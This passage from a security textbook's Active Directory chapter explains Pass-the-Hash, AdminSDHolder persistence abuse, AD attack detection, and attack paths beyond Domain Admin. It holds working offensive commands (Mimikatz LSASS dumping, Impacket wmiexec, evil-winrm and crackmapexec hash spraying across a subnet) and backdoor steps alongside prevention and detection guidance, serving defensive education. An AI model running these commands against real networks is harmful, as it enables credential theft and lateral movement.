### Q7: How does Pass-the-Hash work and what controls prevent it?

**Answer:**

**Mechanism:**
NTLM authentication uses a challenge-response protocol:
1. Client tells server it wants to authenticate
2. Server sends an 8-byte random challenge
3. Client responds with `HMAC-MD5(NT_Hash, challenge + session_data)`

The critical design: the NT hash (MD4 of the password) IS the authentication credential. You never need the plaintext password. An attacker with the NT hash can complete step 3 and authenticate as that user to any service that accepts NTLM.

**How hashes are obtained:**
- LSASS memory dump on a system the user has logged into (`sekurlsa::logonpasswords` via Mimikatz)
- SAM database (local accounts)
- NTDS.dit via DCSync, VSS shadow copy, or direct NTDS.dit extraction
- Network capture + offline cracking is a different attack (NTLMv2 capture)

**Tools for PtH:**
```bash
python3 wmiexec.py -hashes :NTHash domain/user@target  # Impacket
evil-winrm -i target -u user -H NTHash
crackmapexec smb 10.0.0.0/24 -u admin -H NTHash  # Spray entire network
```

**Why it's dangerous:** Lateral movement without knowing any plaintext password. Hash reuse — if a local admin uses the same password on 200 machines and LAPS isn't deployed, one compromised machine gives local admin on all 200.

**Prevention:**
1. **Windows Defender Credential Guard**: protects LSASS in virtualization-based security; hashes cannot be extracted from LSASS while Credential Guard is active
2. **LAPS / Windows LAPS**: unique local admin passwords per machine; PtH of one machine's hash doesn't work on others
3. **Disable NTLM** where possible (or at minimum block NTLMv1 and audit NTLMv2)
4. **Protected Users group**: privileged accounts → no NTLM authentication at all
5. **Restrict local admin**: minimize accounts with local admin rights (limit where hashes can be cached)
6. **Network segmentation**: even with a hash, target must be network-reachable; limit lateral reachability

---

### Q8: What is the AdminSDHolder and how can attackers abuse it?

**Answer:**

**What AdminSDHolder is:**
AdminSDHolder is a special container object in Active Directory: `CN=AdminSDHolder,CN=System,DC=corp,DC=local`. It serves as a security descriptor template for "protected" AD objects.

A process called SDProp (Security Descriptor Propagator) runs every 60 minutes on the PDC Emulator. It copies the ACL (access control list) from AdminSDHolder and applies it to all "protected" accounts and groups. Protected accounts include: Domain Admins, Enterprise Admins, Schema Admins, Administrators, Account Operators, Backup Operators, Print Operators, Server Operators, and their members.

The flag `adminCount=1` on an object indicates it's currently or was previously protected.

**Why this exists:** Prevent unauthorized modification of privileged accounts. If someone modifies the ACL of a Domain Admin, SDProp reverts it to match AdminSDHolder within 60 minutes.

**The attack:**
If an attacker has Domain Admin (or sufficient rights), they can modify the AdminSDHolder ACL to add an access control entry for an attacker-controlled account. Within 60 minutes (or immediately if SDProp is triggered), that ACE is propagated to ALL protected accounts. This gives the attacker persistent rights over all privileged accounts — even if they're removed from Domain Admins, their backdoor ACE remains and gets re-propagated.

Example ACE to add: GenericAll (full control) for attacker's user → can now reset Domain Admin password, add to groups, etc.

**Why it's powerful persistence:**
- Survives removal from privileged groups
- Survives reboots
- Survives password resets
- Only eliminated by removing the ACE from AdminSDHolder itself AND waiting for/triggering SDProp
- Very few security tools monitor AdminSDHolder ACL

**Detection:** Monitor `CN=AdminSDHolder,CN=System,DC=...` for ACL changes (Event ID 5136 on this specific object). Alert immediately.

**Cleanup:** Remove the malicious ACE from AdminSDHolder; trigger SDProp manually; audit all protected accounts for the residual ACE before it's propagated away.

---

### Q9: How would you build a detection strategy for Active Directory attacks?

**Answer:**

**Core Principle:** Log everything relevant, alert on high-fidelity signals, investigate behavioral patterns.

**Layer 1: Windows Event Logging (the foundation)**

Critical Event IDs to collect:
- **4624/4625**: Logon success/failure (with logon type — type 3=network, type 10=RemoteInteractive)
- **4648**: Explicit credential logon (indicates PtH/PtT or runas)
- **4662**: Operations on AD objects (DCSync detection, AdminSDHolder changes)
- **4672**: Special privileges assigned to new logon (track privileged account usage)
- **4688**: Process creation (requires command line auditing enabled)
- **4698/4702**: Scheduled task creation/modification (lateral movement persistence)
- **4720/4728/4732**: User creation, group membership changes (backdoor detection)
- **4769**: TGS ticket request (Kerberoasting detection — filter RC4 type 0x17)
- **7045**: New service installed (PsExec, other service-based lateral movement)
- **5136**: AD object modification (ACL changes, dangerous attribute changes)

**Layer 2: Sysmon (enhanced Windows logging)**
- Event 1: Process creation with full command line and hashes
- Event 3: Network connections (source/dest process + IP)
- Event 7: Image loaded (detect Mimikatz DLL loading)
- Event 10: Process access (LSASS access → credential dumping)
- Event 11: File created (malware drops)

**Layer 3: Microsoft Defender for Identity (or equivalent)**
- Specifically designed for AD attack detection
- Detects: Golden Ticket, DCSync, Kerberoasting, PtH, PtT, reconnaissance
- Deploys as agent on Domain Controllers
- Integrates with Microsoft Sentinel/SIEM

**Layer 4: SIEM Rules (custom detection)**
- Kerberoasting: multiple TGS requests (>5) from one account with RC4 encryption in 60 seconds
- AS-REP Roasting: AS-REQ without pre-authentication to multiple accounts
- DCSync: Event 4662 on domain object triggered by non-DC machine account
- BloodHound collection: LDAP queries enumerating ALL objects, ACLs, SPN registrations from workstation
- Lateral movement: single account authenticating to 10+ machines in 10 minutes
- After-hours admin: Domain Admin account logon between midnight and 6AM

**Layer 5: Canary Accounts**
- Create fake "Administrator" account that is never legitimately used
- Any authentication attempt = Golden Ticket or credential stuffing attack
- No false positives, immediate high-confidence alert

**Key detection gaps to know:**
- Silver Tickets: DC never contacted, only detectable at service or network level
- ADCS attacks: certificate request logs (Event 4886) need specific rules
- DCOM lateral movement: uses legitimate COM traffic, hard to distinguish

---

### Q10: Explain why domain admin is not the end goal in modern environments, and what comes after.

**Answer:**

Domain Admin gives you control of a single AD domain. In modern enterprise environments with complex infrastructure, domain admin is often only the beginning.

**1. The Forest Boundary Problem**

The Active Directory forest is the true security boundary, not the domain. A Domain Admin in `child.corp.com` can:
- Access the Global Catalog (contains data from all domains in the forest)
- Forge inter-realm tickets using the cross-domain trust key
- Leverage SID history (if filtering is disabled) to claim identity in parent domain
- Ultimately compromise `corp.com` (the forest root) and therefore become Enterprise Admin — an account with privileges in every domain in the forest

**2. Enterprise Admin — The Real Crown**

Enterprise Admins (EA) is a group that only exists in the forest root domain but has rights across the entire forest:
- Can add/modify schema (affects all domains)
- Has admin rights in every domain by default
- Can create and modify forest trusts

Getting EA = controlling every domain, every system in the entire forest.

**3. Cloud Integration — Going Beyond AD**

Modern organizations federate AD with cloud:
- **Azure AD Connect**: syncs on-premises AD with Azure AD (Entra ID) — AD compromise may sync malicious accounts/attributes to cloud
- **AD FS / SAML SSO**: If ADFS signing certificate is stolen (Golden SAML) — forge SAML assertions for any user → M365, Salesforce, AWS console access
- **Hybrid Joined devices**: Azure AD joined to on-premises AD — compromise of on-premises DA can affect Azure identities
- **Password Hash Sync**: If enabled, on-premises hashes synced to Azure → cloud attack → on-prem access or vice versa

**4. PKI Infrastructure (ADCS)**

If the organization runs ADCS and the CA is compromised:
- Forge certificates for any user forever (until CA certificate rotated)
- Issue code-signing certificates → sign malware → bypasses Windows code signing checks
- Issue SSL certificates → internal MITM attacks
- The CA private key is possibly the most sensitive single piece of data in the organization

**5. Backup Infrastructure**

Once you have DA:
- Backup systems often have credentials to every server
- Backup agents run as SYSTEM or with Domain Admin credentials
- Backup targets contain snapshots of data including database backups
- Compromising backup = access to all historical data, offline credential extraction

**6. OT/ICS Networks (in industrial organizations)**

AD is often used for authentication in operational technology environments:
- SCADA systems use Windows authentication
- Industrial HMIs joined to the domain
- Domain Admin → OT network access → physical process control

**The Modern Attack Path:**
```
Initial access → workstation → LSASS → domain user hash
→ local admin on server → privileged server → DA
→ DCSync → krbtgt → Golden Ticket → Enterprise Admin
→ Forest compromise → ADFS certificate → M365 admin
→ entire email history, SharePoint, cloud storage
→ synced Azure accounts → Azure admin → cloud resources
```

**Defense implication:** Protecting only Domain Admin is insufficient. The complete protection model includes: forest security boundary, certificate authority protection, cloud federation security, backup infrastructure security, and OT/ICS segmentation.

---

*End of Chapter 13: Active Directory Security*

---

*This chapter covered the core attack lifecycle against Active Directory environments: Kerberos protocol weaknesses (Kerberoasting, AS-REP Roasting, Golden/Silver Tickets), lateral movement techniques, privilege escalation to Domain Admin and beyond, ADCS as the dominant modern attack class, and detection/defense strategies. The next chapter covers malware analysis and reverse engineering.*
